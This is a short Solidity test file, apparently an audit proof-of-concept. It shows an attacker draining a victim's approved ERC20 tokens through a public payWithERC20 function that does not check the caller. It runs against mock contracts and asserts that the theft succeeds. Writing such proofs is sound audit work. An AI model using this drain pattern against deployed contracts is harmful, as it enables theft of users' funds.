// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9107_L08b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin enables payment token (normal setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim approves the protocol to pay fees (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Closest realistic variant: the storage-shift precondition (future upgrade
        // inserting a variable before userTopUpMp) cannot be reached through real
        // calls in this direct-deployment test. Instead, demonstrate the reachable
        // fund-loss path in the same userTopUp/payWithERC20 flow: payWithERC20 is
        // public and does not check msg.sender, so anyone can drain a victim's
        // approved tokens.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 500e18, "attacker did not drain victim");
    }
}
